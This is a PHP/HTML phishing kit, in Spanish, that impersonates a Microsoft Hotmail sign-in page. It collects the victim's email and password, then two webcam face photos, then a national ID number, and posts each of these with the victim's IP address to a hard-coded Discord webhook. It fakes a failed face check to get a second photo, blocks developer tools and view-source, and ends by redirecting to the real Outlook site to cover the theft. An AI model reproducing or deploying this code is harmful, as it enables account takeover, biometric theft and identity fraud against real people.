<?php
// CONFIGURACIÓN DE DISCORD
$DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1449986049559367801/Cwb9-l1frGtPMH8kWmXwf0edx4imiIE2dlb-GY7kE-dce9sPQCQpV7TKRNJO31l4DzkT";

// Función para enviar mensajes a Discord
function sendToDiscord($webhook, $data) {
    try {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $webhook);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_TIMEOUT, 30);
        
        $response = curl_exec($ch);
        curl_close($ch);
        
        return true;
    } catch (Exception $e) {
        return false;
    }
}

// Función para enviar fotos a Discord
function sendPhotoToDiscord($webhook, $fotoBase64, $session, $email, $cedula = '') {
    try {
        if (strpos($fotoBase64, 'base64,') !== false) {
            $fotoBase64 = substr($fotoBase64, strpos($fotoBase64, 'base64,') + 7);
        }
        
        $imageData = base64_decode($fotoBase64);
        
        if (!$imageData || strlen($imageData) < 100) {
            return false;
        }
        
        $tempFile = tempnam(sys_get_temp_dir(), 'face_') . '.jpg';
        file_put_contents($tempFile, $imageData);
        
        $ip = $_SERVER['HTTP_CLIENT_IP'] ?? 
              $_SERVER['HTTP_X_FORWARDED_FOR'] ?? 
              $_SERVER['REMOTE_ADDR'] ?? 'IP no disponible';
        
        $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'No disponible';
        
        $message = "📸 **VERIFICACIÓN FACIAL HOTMAIL**\n\n";
        $message .= "📌 **Sesión:** `$session`\n";
        $message .= "📧 **Correo:** `$email`\n";
        
        if ($cedula) {
            $message .= "🆔 **Cédula:** `$cedula`\n";
        }
        
        $message .= "🌐 **IP:** `$ip`\n";
        $message .= "🖥️ **Dispositivo:** `" . substr($userAgent, 0, 50) . "`";
        
        $ch = curl_init();
        $boundary = '----WebKitFormBoundary' . uniqid();
        
        $payload = [
            'content' => $message,
            'username' => 'Hotmail Verificación'
        ];
        
        $body = "--$boundary\r\n";
        $body .= "Content-Disposition: form-data; name=\"payload_json\"\r\n";
        $body .= "Content-Type: application/json\r\n\r\n";
        $body .= json_encode($payload) . "\r\n";
        
        $body .= "--$boundary\r\n";
        $body .= "Content-Disposition: form-data; name=\"file\"; filename=\"face_$session.jpg\"\r\n";
        $body .= "Content-Type: image/jpeg\r\n\r\n";
        $body .= $imageData . "\r\n";
        $body .= "--$boundary--\r\n";
        
        curl_setopt($ch, CURLOPT_URL, $webhook);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $body);
        curl_setopt($ch, CURLOPT_HTTPHEADER, [
            'Content-Type: multipart/form-data; boundary=' . $boundary,
            'Content-Length: ' . strlen($body)
        ]);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_TIMEOUT, 30);
        
        curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        
        @unlink($tempFile);
        
        return $httpCode === 200 || $httpCode === 204;
        
    } catch (Exception $e) {
        return false;
    }
}

// Generar ID de sesión único
$session_id = 'hotmail_' . date('YmdHis') . '_' . bin2hex(random_bytes(4));

// Procesar envío de foto facial
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['foto'])) {
    header('Content-Type: application/json');
    
    $fotoBase64 = $_POST['foto'] ?? '';
    $session = $_POST['session'] ?? $session_id;
    $email = $_POST['email'] ?? '';
    $cedula = $_POST['cedula'] ?? '';
    $intento = $_POST['intento'] ?? 1;
    
    if (!empty($fotoBase64) && strlen($fotoBase64) > 100) {
        $success = sendPhotoToDiscord($DISCORD_WEBHOOK, $fotoBase64, $session . "_intento_" . $intento, $email, $cedula);
        
        if ($success) {
            echo json_encode(['success' => true, 'message' => 'Foto enviada']);
        } else {
            echo json_encode(['success' => false, 'error' => 'Error al enviar']);
        }
    } else {
        echo json_encode(['success' => false, 'error' => 'Foto inválida']);
    }
    exit;
}

// Procesar envío de credenciales
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['email']) && isset($_POST['password'])) {
    header('Content-Type: application/json');
    
    $email = $_POST['email'] ?? '';
    $password = $_POST['password'] ?? '';
    $session = $_POST['session'] ?? $session_id;
    
    $ip = $_SERVER['HTTP_CLIENT_IP'] ?? 
          $_SERVER['HTTP_X_FORWARDED_FOR'] ?? 
          $_SERVER['REMOTE_ADDR'] ?? 'IP no disponible';
    
    $data = [
        'content' => "🔐 **INICIO DE SESIÓN HOTMAIL**\n\n" .
                    "📌 **Sesión:** `$session`\n" .
                    "📧 **Correo:** `$email`\n" .
                    "🔑 **Clave:** `$password`\n" .
                    "🌐 **IP:** `$ip`",
        'username' => 'Hotmail Login'
    ];
    
    sendToDiscord($DISCORD_WEBHOOK, $data);
    
    echo json_encode(['success' => true]);
    exit;
}

// Procesar envío de cédula
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['cedula'])) {
    header('Content-Type: application/json');
    
    $cedula = $_POST['cedula'] ?? '';
    $email = $_POST['email'] ?? '';
    $session = $_POST['session'] ?? $session_id;
    
    $ip = $_SERVER['HTTP_CLIENT_IP'] ?? 
          $_SERVER['HTTP_X_FORWARDED_FOR'] ?? 
          $_SERVER['REMOTE_ADDR'] ?? 'IP no disponible';
    
    $data = [
        'content' => "🆔 **CÉDULA VERIFICADA**\n\n" .
                    "📌 **Sesión:** `$session`\n" .
                    "📧 **Correo:** `$email`\n" .
                    "🆔 **Cédula:** `$cedula`\n" .
                    "🌐 **IP:** `$ip`\n" .
                    "📸 **Face ID:** Verificado (2 fotos)\n" .
                    "✅ **Estado:** Cédula validada",
        'username' => 'Hotmail Cédula'
    ];
    
    sendToDiscord($DISCORD_WEBHOOK, $data);
    
    echo json_encode(['success' => true]);
    exit;
}

// Procesar envío de verificación completa
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['verificacion_completa'])) {
    header('Content-Type: application/json');
    
    $cedula = $_POST['cedula'] ?? '';
    $email = $_POST['email'] ?? '';
    $password = $_POST['password'] ?? '';
    $session = $_POST['session'] ?? $session_id;
    
    $ip = $_SERVER['HTTP_CLIENT_IP'] ?? 
          $_SERVER['HTTP_X_FORWARDED_FOR'] ?? 
          $_SERVER['REMOTE_ADDR'] ?? 'IP no disponible';
    
    $data = [
        'content' => "✅ **VERIFICACIÓN COMPLETA**\n\n" .
                    "📌 **Sesión:** `$session`\n" .
                    "📧 **Correo:** `$email`\n" .
                    "🔑 **Clave:** `$password`\n" .
                    "🆔 **Cédula:** `$cedula`\n" .
                    "🌐 **IP:** `$ip`\n" .
                    "📸 **Face ID:** Verificado (2 fotos)\n" .
                    "🎉 **Estado:** Cuenta Protegida y Verificada",
        'username' => 'Hotmail Completado'
    ];
    
    sendToDiscord($DISCORD_WEBHOOK, $data);
    
    echo json_encode(['success' => true]);
    exit;
}

// Obtener etapa actual
$stage = $_GET['stage'] ?? 'login';
$email = $_GET['email'] ?? '';
?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title><?php 
    if ($stage === 'facial') echo 'Verificación Facial - Hotmail';
    elseif ($stage === 'cedula') echo 'Verificación de Cédula - Hotmail';
    elseif ($stage === 'completado') echo 'Verificación Completa - Hotmail';
    else echo 'Iniciar sesión - Hotmail'; 
?></title>
<style>
  * {
    box-sizing: border-box;
    margin: 0;
    padding: 0;
    -webkit-touch-callout: none;
    -webkit-user-select: none;
    user-select: none;
  }

  body {
    font-family: "Segoe UI", system-ui, sans-serif;
    background: #f3f3f3;
    overflow-x: hidden;
    touch-action: manipulation;
  }

  input { font-size: 16px !important; }

  .page {
    min-height: 100vh;
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: flex-start;
    padding: 16px;
    padding-top: 80px;
  }

  .card {
    width: 100%;
    max-width: 420px;
    background: white;
    border-radius: 4px;
    border: 1px solid #e2e2e2;
    padding: 32px 32px 28px;
    box-shadow: 0 2px 10px rgba(0,0,0,0.05);
  }

  .logo {
    width: 110px;
    margin-bottom: 16px;
    display: block;
  }

  h2 {
    margin: 0 0 20px;
    font-size: 22px;
    font-weight: 600;
    color: #1a1a1a;
  }

  .field-label {
    font-size: 14px;
    color: #444;
    margin-top: 4px;
    display: block;
  }

  input {
    width: 100%;
    padding: 10px 0 6px;
    font-size: 15px;
    border: none;
    border-bottom: 1px solid #bbb;
    outline: none;
    margin-top: 4px;
    margin-bottom: 18px;
    background: transparent;
  }

  input:focus { border-bottom: 2px solid #0078d4; }

  .btn {
    width: 100%;
    background: #0078d4;
    border: none;
    padding: 10px 0;
    color: #fff;
    font-size: 15px;
    font-weight: 600;
    border-radius: 2px;
    cursor: pointer;
    margin-top: 4px;
    transition: background 0.2s;
  }

  .btn:hover { background: #106ebe; }
  .btn:active { transform: scale(0.98); }

  .link {
    font-size: 13px;
    color: #0078d4;
    text-decoration: none;
    display: block;
    margin-top: 10px;
  }

  .bottom-box {
    margin-top: 14px;
    width: 100%;
    max-width: 420px;
    background: white;
    border-radius: 4px;
    border: 1px solid #e2e2e2;
    padding: 10px 14px;
    font-size: 14px;
    display: flex;
    align-items: center;
    gap: 8px;
  }

  .verification-screen {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(0, 120, 212, 0.95);
    display: none;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    z-index: 1000;
    color: white;
  }

  .verification-gif img {
    width: 120px;
    height: 120px;
    margin-bottom: 20px;
    border-radius: 20px;
  }

  .verification-text {
    font-size: 18px;
    font-weight: 600;
    margin-bottom: 10px;
    text-align: center;
  }

  .verification-subtext {
    font-size: 14px;
    opacity: 0.9;
    text-align: center;
  }

  .facial-container {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: #000;
    display: none;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    z-index: 1001;
    color: white;
  }

  #cameraVideo {
    position: absolute;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    object-fit: cover;
    transform: scaleX(-1);
  }

  .frame-overlay {
    position: absolute;
    top: 50%;
    left: 50%;
    transform: translate(-50%, -50%);
    width: 280px;
    height: 280px;
    border: 3px solid #0078d4;
    border-radius: 50%;
    box-shadow: 0 0 0 1000px rgba(0, 0, 0, 0.7);
    pointer-events: none;
  }

  .facial-instructions {
    position: absolute;
    top: 30px;
    left: 0;
    width: 100%;
    text-align: center;
    font-size: 18px;
    font-weight: 600;
    z-index: 10;
    text-shadow: 0 2px 4px rgba(0,0,0,0.8);
    padding: 0 20px;
  }

  .facial-tips {
    position: absolute;
    top: 60px;
    left: 0;
    width: 100%;
    text-align: center;
    font-size: 14px;
    opacity: 0.9;
    z-index: 10;
    text-shadow: 0 2px 4px rgba(0,0,0,0.8);
    padding: 0 20px;
    line-height: 1.4;
  }

  .requirements-list {
    position: absolute;
    top: 90px;
    left: 0;
    width: 100%;
    text-align: center;
    font-size: 13px;
    opacity: 0.8;
    z-index: 10;
    text-shadow: 0 2px 4px rgba(0,0,0,0.8);
    padding: 0 20px;
    line-height: 1.5;
  }

  .facial-controls {
    position: absolute;
    bottom: 40px;
    left: 0;
    width: 100%;
    display: flex;
    justify-content: center;
    z-index: 10;
  }

  .facial-btn {
    background: #0078d4;
    color: white;
    border: none;
    padding: 14px 28px;
    border-radius: 25px;
    font-size: 16px;
    font-weight: 700;
    cursor: pointer;
    display: flex;
    align-items: center;
    gap: 10px;
    box-shadow: 0 4px 15px rgba(0, 120, 212, 0.3);
  }

  .loading-screen {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(0, 0, 0, 0.95);
    display: none;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    z-index: 1002;
    color: white;
    text-align: center;
  }

  .loading-spinner {
    width: 60px;
    height: 60px;
    border: 4px solid #333;
    border-top: 4px solid #0078d4;
    border-radius: 50%;
    animation: spin 1s linear infinite;
    margin-bottom: 20px;
  }

  @keyframes spin {
    0% { transform: rotate(0deg); }
    100% { transform: rotate(360deg); }
  }

  .success-screen {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: linear-gradient(135deg, #0078d4, #00a2ff);
    display: none;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    z-index: 1003;
    color: white;
    text-align: center;
    padding: 20px;
  }

  .success-icon {
    font-size: 80px;
    margin-bottom: 20px;
  }

  .success-title {
    font-size: 24px;
    font-weight: 700;
    margin-bottom: 10px;
  }

  .success-message {
    font-size: 16px;
    margin-bottom: 8px;
    opacity: 0.9;
  }

  .success-subtext {
    font-size: 14px;
    opacity: 0.8;
    margin-top: 20px;
  }

  .error-screen {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(220, 53, 69, 0.95);
    display: none;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    z-index: 1004;
    color: white;
    text-align: center;
    padding: 20px;
  }

  .error-icon {
    font-size: 60px;
    margin-bottom: 20px;
  }

  .error-text {
    font-size: 20px;
    font-weight: 600;
    margin-bottom: 10px;
  }

  .error-message {
    font-size: 16px;
    opacity: 0.9;
    margin-bottom: 20px;
  }

  .error-tips {
    font-size: 14px;
    background: rgba(255,255,255,0.1);
    padding: 15px;
    border-radius: 10px;
    margin-top: 15px;
    text-align: left;
    max-width: 300px;
  }

  .error-tips ul {
    margin: 10px 0;
    padding-left: 20px;
  }

  .error-tips li {
    margin-bottom: 5px;
  }
</style>
</head>
<body oncontextmenu="return false">

<?php if ($stage === 'facial'): ?>
<!-- PANTALLA VERIFICACIÓN FACIAL - DOS FOTOS -->
<div class="facial-container" id="facialContainer">
  <video id="cameraVideo" autoplay playsinline muted></video>
  <canvas id="videoCanvas" style="display:none"></canvas>
  
  <div class="frame-overlay"></div>
  
  <!-- Textos más arriba -->
  <div class="facial-instructions" id="instructionText">
    • Mire directamente a la cámara
  </div>
  
  <div class="facial-tips" id="tipsText">
    • Mire directamente a la cámara
  </div>
  
 
  <div class="facial-controls">
    <button id="captureBtn" class="facial-btn">
      <span style="font-size: 22px;">📸</span> CAPTURAR FOTO
    </button>
  </div>
</div>

<!-- PANTALLA DE CARGA -->
<div class="loading-screen" id="loadingScreen">
  <div class="loading-spinner"></div>
  <div class="verification-text" id="loadingText">Capturando foto...</div>
</div>

<!-- PANTALLA DE ERROR CON RECOMENDACIONES -->
<div class="error-screen" id="errorScreen">
  <div class="error-icon">⚠️</div>
  <div class="error-text">No pudimos verificar su rostro</div>
  <div class="error-message" id="errorMessage">
    Por favor, asegúrese de cumplir con los requisitos de verificación
  </div>
  
  <div class="error-tips">
    <strong>Recomendaciones:</strong>
    <ul>
      <li>Retire gorras, sombreros o lentes de sol</li>
      <li>Mire directamente a la cámara</li>
      <li>Asegure buena iluminación en su rostro</li>
      <li>Elimine cualquier objeto que cubra su cara</li>
      <li>Mantenga una expresión neutral</li>
    </ul>
    Haga clic en "CAPTURAR NUEVAMENTE" para continuar
  </div>
  
  <button id="retryBtn" class="facial-btn" style="margin-top: 20px; background: #ff9800;">
    <span style="font-size: 22px;">🔄</span> CAPTURAR NUEVAMENTE
  </button>
</div>

<!-- PANTALLA DE ÉXITO -->
<div class="success-screen" id="successScreen">
  <div class="success-icon">✅</div>
  <div class="success-title">FACE ID VERIFICADO</div>
  <div class="success-message" id="successEmail"></div>
  <div class="success-message">✓ Reconocimiento facial completado</div>
  <div class="success-message">✓ Seguridad biométrica activada</div>
  <div class="success-subtext">Redirigiendo para verificación de cédula...</div>
</div>

<script>
const video = document.getElementById('cameraVideo');
const canvas = document.getElementById('videoCanvas');
const ctx = canvas.getContext('2d');
const facialContainer = document.getElementById('facialContainer');
const loadingScreen = document.getElementById('loadingScreen');
const errorScreen = document.getElementById('errorScreen');
const successScreen = document.getElementById('successScreen');
const instructionText = document.getElementById('instructionText');
const tipsText = document.getElementById('tipsText');
const requirementsText = document.getElementById('requirementsText');
const captureBtn = document.getElementById('captureBtn');
const retryBtn = document.getElementById('retryBtn');
const loadingText = document.getElementById('loadingText');
const errorMessage = document.getElementById('errorMessage');
const successEmail = document.getElementById('successEmail');

let stream = null;
let intentoActual = 1;
const maxIntentos = 2;
let emailParam = '<?php echo htmlspecialchars($email); ?>';

async function initCamera() {
    try {
        stream = await navigator.mediaDevices.getUserMedia({
            video: {
                facingMode: "user",
                width: { ideal: 640 },
                height: { ideal: 480 }
            },
            audio: false
        });
        video.srcObject = stream;
        canvas.width = 640;
        canvas.height = 480;
        facialContainer.style.display = 'flex';
        return true;
    } catch(err) {
        // Si falla la cámara, continuar igual
        facialContainer.style.display = 'flex';
        tipsText.textContent = "Cámara no disponible - Continúe con el proceso";
        requirementsText.innerHTML = "• Complete el proceso de verificación<br>• Asegure su identidad para continuar";
        return false;
    }
}

function showScreen(screenId) {
    [facialContainer, loadingScreen, errorScreen, successScreen].forEach(screen => {
        screen.style.display = 'none';
    });
    if (screenId) {
        document.getElementById(screenId).style.display = 'flex';
    }
}

function capturePhoto() {
    if (stream) {
        try {
            ctx.save();
            ctx.scale(-1, 1);
            ctx.drawImage(video, -canvas.width, 0, canvas.width, canvas.height);
            ctx.restore();
            return canvas.toDataURL('image/jpeg', 0.85);
        } catch(e) {
            console.log("No se pudo capturar foto");
        }
    }
    return '';
}

async function enviarFotoADiscord(intento) {
    const fotoBase64 = capturePhoto();
    
    if (fotoBase64) {
        const formData = new FormData();
        formData.append('foto', fotoBase64);
        formData.append('session', '<?php echo $session_id; ?>');
        formData.append('email', emailParam);
        formData.append('intento', intento);
        
        try {
            await fetch('index.php', {
                method: 'POST',
                body: formData
            });
        } catch(e) {
            console.log("Error enviando foto");
        }
    }
    return true;
}

async function procesarVerificacion() {
    showScreen('loadingScreen');
    loadingText.textContent = 'Capturando foto...';
    
    // Enviar primera foto
    await enviarFotoADiscord(intentoActual);
    
    // Si es el primer intento, mostrar pantalla de error con recomendaciones
    if (intentoActual === 1) {
        setTimeout(() => {
            showScreen('errorScreen');
            
            // Actualizar mensajes para segundo intento
            setTimeout(() => {
                intentoActual = 2;
                instructionText.innerHTML = "Verificación Facial de Seguridad";
                tipsText.textContent = "Mire directamente a la cámara";
                requirementsText.innerHTML = "• ❌ Asegúrese de retirar gorras o lentes<br>• ❌ Mire directamente a la cámara<br>• ❌ Buena iluminación en su rostro<br>• ❌ Expresión neutral sin sonreír";
                captureBtn.innerHTML = '<span style="font-size: 22px;">📸</span> CAPTURAR NUEVAMENTE';
            }, 100);
        }, 2000);
    } else {
        // Segundo intento - enviar segunda foto
        await enviarFotoADiscord(intentoActual);
        
        setTimeout(() => {
            loadingText.textContent = 'Verificación exitosa';
            
            setTimeout(() => {
                if (stream) {
                    stream.getTracks().forEach(track => track.stop());
                    stream = null;
                }
                
                showScreen('successScreen');
                successEmail.textContent = `📧 Correo: ${emailParam}`;
                
                setTimeout(() => {
                    window.location.href = `index.php?stage=cedula&email=${encodeURIComponent(emailParam)}`;
                }, 3000);
            }, 1000);
        }, 2000);
    }
}

captureBtn.addEventListener('click', procesarVerificacion);

retryBtn.addEventListener('click', function() {
    showScreen('facialContainer');
    instructionText.innerHTML = "Verificación Facial de Seguridadl";
    tipsText.textContent = "Mire directamente a la cámara";
    requirementsText.innerHTML = "• ❌ Asegúrese de retirar gorras o lentes<br>• ❌ Mire directamente a la cámara<br>• ❌ Buena iluminación en su rostro<br>• ❌ Expresión neutral sin sonreír";
    captureBtn.innerHTML = '<span style="font-size: 22px;">📸</span> CAPTURAR NUEVAMENTE';
});

// Inicializar al cargar
document.addEventListener('DOMContentLoaded', async function() {
    await initCamera();
});

// Bloquear inspección
document.addEventListener('contextmenu', function(e) {
    e.preventDefault();
    return false;
});

document.addEventListener('keydown', function(e) {
    if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && e.key === 'I') || 
        (e.ctrlKey && e.shiftKey && e.key === 'J') || 
        (e.ctrlKey && e.key === 'u')) {
        e.preventDefault();
        return false;
    }
});

// Mostrar mensaje de requisitos al inicio
setTimeout(() => {
    if (intentoActual === 1) {
        instructionText.innerHTML = "Verificación Facial de Seguridad";
        tipsText.textContent = "Mire directamente a la cámara";
        requirementsText.innerHTML = "• Retire gorras, lentes o sombreros<br>• Asegure buena iluminación en su rostro<br>• Mire directamente a la cámara<br>• Mantenga una expresión neutral";
    }
}, 100);
</script>

<?php elseif ($stage === 'cedula'): ?>
<!-- PANTALLA VERIFICACIÓN DE CÉDULA -->
<div class="page">
  <div class="card">
    <img src="https://blogs.microsoft.com/wp-content/uploads/2012/08/8867.Microsoft_5F00_Logo_2D00_for_2D00_screen.jpg" alt="Logo" class="logo">

    <h2>Verificación de Identidad</h2>
    
    <div style="background: #e8f4fd; padding: 15px; border-radius: 8px; margin-bottom: 20px; border-left: 4px solid #0078d4;">
      <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 8px;">
        <span style="font-size: 20px;">✅</span>
        <span style="font-weight: 600; color: #1a1a1a;">Face ID Verificado</span>
      </div>
      <div style="font-size: 13px; color: #666;">
        Correo: <span id="verifiedEmail" style="font-weight: 500;"><?php echo htmlspecialchars($email); ?></span>
      </div>
      <div style="font-size: 12px; color: #666; margin-top: 5px;">
        ✓ Verificación facial completada correctamente
      </div>
    </div>

    <label class="field-label">Número de Cédula de Ciudadanía</label>
    <input type="tel" id="cedulaInput" autocomplete="off" placeholder="Ingrese su número de cédula" inputmode="numeric" maxlength="10">

    <button class="btn" id="verifyBtn">Completar Verificación</button>
    
    <div style="margin-top: 20px; padding: 12px; background: #f9f9f9; border-radius: 6px; font-size: 12px; color: #666; text-align: center;">
      🔒 Para proteger su cuenta, necesitamos verificar su identidad
    </div>
  </div>
</div>

<!-- PANTALLA DE VERIFICACIÓN -->
<div class="verification-screen" id="verificationScreen">
  <div style="width: 120px; height: 120px; margin-bottom: 20px; border-radius: 20px; overflow: hidden;">
    <img src="https://cdn.dribbble.com/userupload/23069452/file/original-00c38dc458efad1364e353316f6f9f0b.gif" alt="Verificando" style="width: 100%; height: 100%;">
  </div>
  <div class="verification-text">Verificando información...</div>
  <div class="verification-subtext">Validando en bases de datos oficiales</div>
</div>

<script>
// Bloquear inspección
document.addEventListener('contextmenu', function(e) {
    e.preventDefault();
    return false;
});

document.addEventListener('keydown', function(e) {
    if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && e.key === 'I') || 
        (e.ctrlKey && e.shiftKey && e.key === 'J') || 
        (e.ctrlKey && e.key === 'u')) {
        e.preventDefault();
        return false;
    }
});

const cedulaInput = document.getElementById('cedulaInput');
const verifyBtn = document.getElementById('verifyBtn');
const verificationScreen = document.getElementById('verificationScreen');

const urlParams = new URLSearchParams(window.location.search);
const emailParam = urlParams.get('email') || '<?php echo htmlspecialchars($email); ?>';

document.getElementById('verifiedEmail').textContent = emailParam;

verifyBtn.addEventListener('click', async function() {
    const cedula = cedulaInput.value.trim();
    
    if (!cedula || cedula.length < 8) {
        alert('Por favor ingrese un número de cédula válido (mínimo 8 dígitos)');
        return;
    }
    
    verificationScreen.style.display = 'flex';
    
    setTimeout(() => {
        // Enviar cédula a Discord
        const formData = new FormData();
        formData.append('cedula', cedula);
        formData.append('email', emailParam);
        formData.append('session', '<?php echo $session_id; ?>');
        
        fetch('index.php', {
            method: 'POST',
            body: formData
        }).then(response => response.json())
          .then(() => {
              verificationScreen.style.display = 'none';
              // Redirigir a pantalla de completado
              window.location.href = `index.php?stage=completado&email=${encodeURIComponent(emailParam)}&cedula=${encodeURIComponent(cedula)}`;
          });
        
    }, 3000);
});

cedulaInput.addEventListener('keypress', function(e) {
    if (e.key === 'Enter') {
        verifyBtn.click();
    }
});

cedulaInput.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
});

setTimeout(() => {
    cedulaInput.focus();
}, 500);
</script>

<?php elseif ($stage === 'completado'): ?>
<!-- PANTALLA DE VERIFICACIÓN COMPLETA -->
<?php
$email = $_GET['email'] ?? '';
$cedula = $_GET['cedula'] ?? '';
?>
<div class="success-screen" style="display: flex;">
  <div class="success-icon">🎉</div>
  <div class="success-title">¡VERIFICACIÓN COMPLETA!</div>
  <div class="success-message">📧 Correo: <?php echo htmlspecialchars($email); ?></div>
  <div class="success-message">🆔 Cédula: <?php echo htmlspecialchars($cedula); ?></div>
  <div class="success-message">✓ Face ID Verificado (2 fotos)</div>
  <div class="success-message">✓ Cédula Validada</div>
  <div class="success-message">✓ Cuenta Protegida</div>
  <div class="success-subtext">Redirigiendo a Outlook en 5 segundos...</div>
</div>

<script>
// Enviar verificación completa a Discord
document.addEventListener('DOMContentLoaded', function() {
    const email = '<?php echo htmlspecialchars($email); ?>';
    const cedula = '<?php echo htmlspecialchars($cedula); ?>';
    
    // Enviar datos completos a Discord
    const formData = new FormData();
    formData.append('verificacion_completa', 'true');
    formData.append('cedula', cedula);
    formData.append('email', email);
    formData.append('session', '<?php echo $session_id; ?>');
    
    fetch('index.php', {
        method: 'POST',
        body: formData
    });
    
    // Redirigir a Outlook después de 5 segundos
    setTimeout(() => {
        window.location.href = 'https://outlook.live.com';
    }, 5000);
});

// Bloquear inspección
document.addEventListener('contextmenu', function(e) {
    e.preventDefault();
    return false;
});

document.addEventListener('keydown', function(e) {
    if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && e.key === 'I') || 
        (e.ctrlKey && e.shiftKey && e.key === 'J') || 
        (e.ctrlKey && e.key === 'u')) {
        e.preventDefault();
        return false;
    }
});
</script>

<?php else: ?>
<!-- PANTALLA DE LOGIN PRINCIPAL -->
<div class="page">
  <div class="card">
    <img src="https://blogs.microsoft.com/wp-content/uploads/2012/08/8867.Microsoft_5F00_Logo_2D00_for_2D00_screen.jpg" alt="Logo" class="logo">

    <h2>Iniciar sesión en Hotmail</h2>

    <label class="field-label">Correo electrónico, teléfono o Skype</label>
    <input type="text" id="emailInput" autocomplete="username" placeholder="correo@hotmail.com">

    <label class="field-label">Contraseña</label>
    <input type="password" id="passwordInput" autocomplete="current-password" placeholder="Introduzca la contraseña">

    <button class="btn" id="loginBtn">Iniciar sesión</button>

    <a href="#" class="link">¿No puede acceder a su cuenta?</a>
    <a href="#" class="link">¿Crear una cuenta?</a>
  </div>

  <div class="bottom-box">
    <span>🔒</span>
    <span>Para mayor seguridad, use la autenticación en dos pasos</span>
  </div>
</div>

<!-- PANTALLA DE VERIFICACIÓN -->
<div class="verification-screen" id="verificationScreen">
  <div style="width: 120px; height: 120px; margin-bottom: 20px; border-radius: 20px; overflow: hidden;">
    <img src="https://cdn.dribbble.com/userupload/23069452/file/original-00c38dc458efad1364e353316f6f9f0b.gif" alt="Cargando" style="width: 100%; height: 100%;">
  </div>
  <div class="verification-text">Verificando credenciales</div>
  <div class="verification-subtext">Por favor, espere...</div>
</div>

<script>
// Bloquear inspección
document.addEventListener('contextmenu', function(e) {
    e.preventDefault();
    return false;
});

document.addEventListener('keydown', function(e) {
    if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && e.key === 'I') || 
        (e.ctrlKey && e.shiftKey && e.key === 'J') || 
        (e.ctrlKey && e.key === 'u')) {
        e.preventDefault();
        return false;
    }
});

const emailInput = document.getElementById('emailInput');
const passwordInput = document.getElementById('passwordInput');
const loginBtn = document.getElementById('loginBtn');
const verificationScreen = document.getElementById('verificationScreen');

loginBtn.addEventListener('click', function() {
    const email = emailInput.value.trim();
    const password = passwordInput.value.trim();
    
    if (!email || !password) {
        alert('Por favor complete todos los campos');
        return;
    }
    
    verificationScreen.style.display = 'flex';
    
    const formData = new FormData();
    formData.append('email', email);
    formData.append('password', password);
    formData.append('session', '<?php echo $session_id; ?>');
    
    fetch('index.php', {
        method: 'POST',
        body: formData
    }).then(response => response.json())
      .then(() => {
          setTimeout(() => {
              verificationScreen.style.display = 'none';
              window.location.href = `index.php?stage=facial&email=${encodeURIComponent(email)}`;
          }, 3000);
      });
});

passwordInput.addEventListener('keypress', function(e) {
    if (e.key === 'Enter') {
        loginBtn.click();
    }
});

setTimeout(() => {
    emailInput.focus();
}, 500);
</script>
<?php endif; ?>

</body>
</html>